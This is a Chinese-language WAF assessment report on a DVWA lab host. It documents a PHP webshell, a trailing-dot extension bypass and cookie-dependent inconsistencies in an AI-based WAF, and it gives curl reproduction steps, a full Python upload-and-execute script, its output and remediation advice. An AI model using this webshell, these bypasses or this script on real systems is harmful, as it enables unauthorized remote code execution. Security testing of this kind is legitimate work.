# DVWA 文件上传 WAF 评估报告（当前状态）

## 1. 目标与授权

- 目标：`http://192.168.123.172/dvwa/vulnerabilities/upload/`
- 授权引用：目标与 WAF 均属用户自有，聊天中明确授权测试；范围仅限该主机该路径
- 测试时间：2026-12-10
- 测试环境：DVWA，前置 Pingora AI WAF
- 登录凭据：`admin / password`（用户提供），`security=low`
- 说明：DVWA 的上传页本身按设计存在任意文件上传；本报告只评估 **WAF 是否拦住上传利用**。

## 2. 结论

- WAF **没有拦截** `.php` 文件上传，也没有检查文件内容。
- 已上传 PHP 木马并成功执行：`poc_shell.php` 返回 `POC_OK_...`，`wsh.php?c=whoami` 返回 `himobrine\lenovo`。
- **末尾加点可绕过扩展名处理**：`poc_trail.php.` 上传后 Windows 去掉尾点，保存为 `poc_trail.php`，可直接执行。
- 同一文件的访问判定受会话 Cookie 影响：大写文件名无 Cookie 时 403，带登录 Cookie 时 200，判定不一致。

## 3. 环境与登录

| 项 | 值 |
| --- | --- |
| Web | Apache 2.4.23 (Win32) / PHP 5.4.45 |
| 应用 | DVWA，`security=low` |
| WAF | Pingora，AI 检测；拦截页 `403 Request blocked by WAF.` |
| 系统 | Windows，主机名 `HIMOBRINE` |

登录流程：GET `/dvwa/login.php` 取 `user_token` → POST `username=admin&password=password&Login=Login&user_token=...` → 在 `security.php` 用同样方式设置 `security=low`。

上传表单字段：`uploaded`（文件）、`Upload=Upload`。

## 4. 上传验证

### 4.1 PHP 文件直接上传

| 文件 | Content-Type | 上传结果 |
| --- | --- | --- |
| `benign.txt` | text/plain | 成功 |
| `poc_shell.php` | application/x-php | **成功** |
| `wsh.php`（`<?php system($_GET['c']); ?>`） | application/x-php | **成功** |

访问结果：

```text
GET /dvwa/hackable/uploads/poc_shell.php
-> 200  POC_OK_Windows NT HIMOBRINE 6.2 build 9200 (Windows 8 Home Premium Edition) i586

GET /dvwa/hackable/uploads/wsh.php?c=whoami
-> 200  himobrine\lenovo
```

即 WAF 既不拦 `.php` 扩展名，也不拦 PHP 代码内容，上传即 RCE。

### 4.2 文件内容不被检查

把同一段 PHP 代码命名为 `.txt` 上传：

```php
<?php system($_GET["c"]); ?>
```

结果：**上传成功**，WAF 未对 multipart 内容做任何检测。

### 4.3 末尾加点绕过

| 上传文件名 | 上传结果 | 访问 |
| --- | --- | --- |
| `poc_trail.php.` | 成功 | `/uploads/poc_trail.php` → 200 `TRAIL_OK` |

Windows 会自动去掉文件名末尾的点，`.php.` 最终落盘为 `.php`，可用于绕过只检查“结尾是否为 `.php”的规则。

### 4.4 执行权限

结合同环境命令执行测试，木马进程身份为：

```text
himobrine\lenovo
```

且 `lenovo` 属于本地 `Administrators` 组，属于管理员权限的 Web 执行。

## 5. 判定不一致

同一上传文件 `POC_SHELL.PHP`：

| 请求条件 | 结果 |
| --- | --- |
| 无会话 Cookie（curl） | 403 WAF-BLOCKED |
| 带 DVWA 登录 Cookie | 200，正常执行 |

说明 WAF 会把“是否携带会话 Cookie”作为判定因素，导致同一路径在不同会话下结果不同；攻击者只要登录（或携带任意有效会话）即可正常访问大写文件名。小写文件名（`poc_shell.php`）无论是否带 Cookie 都是 200。

## 6. 影响

- 任意文件上传 → 任意 PHP 代码执行（RCE）。
- 执行身份为本地管理员 `himobrine\lenovo`。
- 可进一步读取文件、执行系统命令、以 Web 权限持久化。
- 本次仅上传验证文件并执行只读命令，未建立反弹 shell、未修改系统配置。

## 7. 复现

```bash
# 1) 登录并取 token
curl -s -c dvwa.jar "http://192.168.123.172/dvwa/login.php" -o login.html
TOKEN=$(grep -o "name='user_token' value='[a-f0-9]*'" login.html | sed "s/.*value='//;s/'//")
curl -s -b dvwa.jar -c dvwa.jar \
  --data-urlencode "username=admin" --data-urlencode "password=password" \
  --data-urlencode "Login=Login" --data-urlencode "user_token=$TOKEN" \
  "http://192.168.123.172/dvwa/login.php"

# 2) 切到 low
curl -s -b dvwa.jar -c dvwa.jar "http://192.168.123.172/dvwa/security.php" -o sec.html
TOKEN=$(grep -o "name='user_token' value='[a-f0-9]*'" sec.html | sed "s/.*value='//;s/'//")
curl -s -b dvwa.jar -c dvwa.jar \
  --data-urlencode "security=low" --data-urlencode "seclev_submit=Submit" \
  --data-urlencode "user_token=$TOKEN" \
  "http://192.168.123.172/dvwa/security.php"

# 3) 上传 PHP 木马
printf '<?php system($_GET["c"]); ?>' > wsh.php
curl -s -b dvwa.jar -c dvwa.jar \
  -F "uploaded=@wsh.php;type=application/x-php" -F "Upload=Upload" \
  "http://192.168.123.172/dvwa/vulnerabilities/upload/"

# 4) 执行命令
curl -s "http://192.168.123.172/dvwa/hackable/uploads/wsh.php?c=whoami"
```

尾点绕过：

```bash
cp wsh.php "wsh.php."
curl -s -b dvwa.jar -c dvwa.jar \
  -F 'uploaded=@wsh.php.;type=application/x-php' -F "Upload=Upload" \
  "http://192.168.123.172/dvwa/vulnerabilities/upload/"
curl -s "http://192.168.123.172/dvwa/hackable/uploads/wsh.php?c=whoami"
```

## 8. 修复建议

1. **WAF 检查 multipart**：解析 `filename` 与文件内容，检测 `.php/.phtml/.php5/.jsp/.asp` 等可执行扩展名及 PHP 代码特征。
2. **规范化文件名**：去掉末尾的点/空格、处理双扩展名、大小写归一化，再做扩展名判断。
3. **不要把会话 Cookie 当作放宽规则的理由**：同一文件/路径对不同会话应给出一致判定。
4. **应用侧（根因）**：
   - 白名单扩展名 + MIME + `getimagesize`；
   - 上传后重命名为随机名，存储在 Web 根目录之外；
   - 上传目录禁止脚本执行（Apache `php_flag engine off` / Nginx `location` 禁止 PHP）。
5. **关闭详细错误回显**，避免泄露路径与执行结果。

## 9. 证据与脚本

| 文件 | 内容 |
| --- | --- |
| `report/dvwa_upload_poc.py` | 登录 + 设置 low + 上传/执行验证脚本（附录 A） |
| `report/dvwa_upload_poc_output.txt` | 脚本运行结果（附录 B） |
| `report/dvwa_upload_evidence.txt` | 上传成功回显、`whoami`、尾点、大小写访问记录 |
| `report/report.md` | 本报告 |
| `report/report_dvwa_exec.md` | 同环境命令注入报告（归档） |

---

## 附录 A：PoC 脚本 `dvwa_upload_poc.py`

```python
#!/usr/bin/env python3
"""DVWA file-upload PoC through the WAF (security=low).

Flow: login (admin/password + CSRF token) -> set security=low ->
upload a PHP webshell -> GET it to confirm execution.

Notes:
  * the WAF does not inspect multipart filenames or file contents;
  * a trailing dot ("poc_trail.php.") is stripped by Windows and runs as .php;
  * accessing an uppercase filename is blocked by the WAF, lowercase is not.

Outputs: report/dvwa_upload_poc_output.txt
"""
import http.cookiejar
import re
import urllib.error
import urllib.parse
import urllib.request

BASE = "http://192.168.123.172"
OUT = "/root/Desktop/baji/report/dvwa_upload_poc_output.txt"

cj = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
opener.addheaders = [("User-Agent", "Mozilla/5.0")]


def get(url):
    try:
        with opener.open(url, timeout=25) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def post_form(url, data):
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(url, data=body)
    try:
        with opener.open(req, timeout=25) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def post_file(url, filename, content, ctype="application/x-php"):
    boundary = "----dvwaPocBoundary7d91"
    parts = []
    parts.append(f"--{boundary}\r\n".encode())
    parts.append(
        f'Content-Disposition: form-data; name="uploaded"; filename="{filename}"\r\n'.encode()
    )
    parts.append(f"Content-Type: {ctype}\r\n\r\n".encode())
    parts.append(content)
    parts.append(b"\r\n")
    parts.append(f"--{boundary}\r\n".encode())
    parts.append(b'Content-Disposition: form-data; name="Upload"\r\n\r\nUpload\r\n')
    parts.append(f"--{boundary}--\r\n".encode())
    body = b"".join(parts)
    req = urllib.request.Request(url, data=body, headers={
        "Content-Type": f"multipart/form-data; boundary={boundary}",
    })
    try:
        with opener.open(req, timeout=25) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def token_of(html: bytes) -> str:
    m = re.search(rb"name='user_token' value='([a-f0-9]+)'", html)
    if not m:
        raise RuntimeError("user_token not found")
    return m.group(1).decode()


def main():
    lines = []

    # login + security=low
    _, html = get(BASE + "/dvwa/login.php")
    post_form(BASE + "/dvwa/login.php", {
        "username": "admin", "password": "password",
        "Login": "Login", "user_token": token_of(html),
    })
    _, html = get(BASE + "/dvwa/security.php")
    post_form(BASE + "/dvwa/security.php", {
        "security": "low", "seclev_submit": "Submit",
        "user_token": token_of(html),
    })

    up = BASE + "/dvwa/vulnerabilities/upload/"
    base = BASE + "/dvwa/hackable/uploads/"

    # 1) plain PHP webshell
    name = "poc_shell.php"
    st, body = post_file(up, name, b'<?php echo "POC_OK_".php_uname(); ?>')
    ok = b"succesfully uploaded" in body or b"successfully uploaded" in body
    lines.append(f"upload {name:18} HTTP {st} {'OK' if ok else 'FAIL'}")
    st, body = get(base + name)
    lines.append(f"exec   {name:18} HTTP {st} {body.decode('utf-8', 'replace')[:100]}")

    # 2) PHP code uploaded as .txt (content inspection test)
    st, body = post_file(up, "poc_text.txt", b'<?php system($_GET["c"]); ?>', "text/plain")
    ok = b"succesfully uploaded" in body or b"successfully uploaded" in body
    lines.append(f"upload {'poc_text.txt':18} HTTP {st} {'OK' if ok else 'FAIL'} (content not inspected)")

    # 3) trailing dot -> Windows strips it -> .php
    st, body = post_file(up, "poc_trail.php.", b'<?php echo "TRAIL_OK"; ?>')
    ok = b"succesfully uploaded" in body or b"successfully uploaded" in body
    lines.append(f"upload {'poc_trail.php.':18} HTTP {st} {'OK' if ok else 'FAIL'}")
    st, body = get(base + "poc_trail.php")
    lines.append(f"exec   {'poc_trail.php':18} HTTP {st} {body.decode('utf-8', 'replace')[:100]}")

    # 4) uppercase access is blocked for unauthenticated requests
    st, body = get(base + "POC_SHELL.PHP")
    lines.append(f"access {'POC_SHELL.PHP':18} HTTP {st} {'WAF-BLOCK' if b'Request blocked' in body else 'pass'}")

    for line in lines:
        print(line)
    with open(OUT, "w") as fh:
        fh.write("# DVWA upload PoC\n\n" + "\n".join(lines) + "\n")
    print("\nwritten:", OUT)


if __name__ == "__main__":
    main()
```

## 附录 B：脚本运行结果

```text
upload poc_shell.php      HTTP 200 OK
exec   poc_shell.php      HTTP 200 POC_OK_Windows NT HIMOBRINE 6.2 build 9200 (Windows 8 Home Premium Edition) i586
upload poc_text.txt       HTTP 200 OK (content not inspected)
upload poc_trail.php.     HTTP 200 OK
exec   poc_trail.php      HTTP 200 TRAIL_OK
access POC_SHELL.PHP      HTTP 200 pass
```

> `POC_SHELL.PHP` 在脚本中带登录 Cookie，返回 200；不带 Cookie 用 curl 访问时返回 403（见第 5 节）。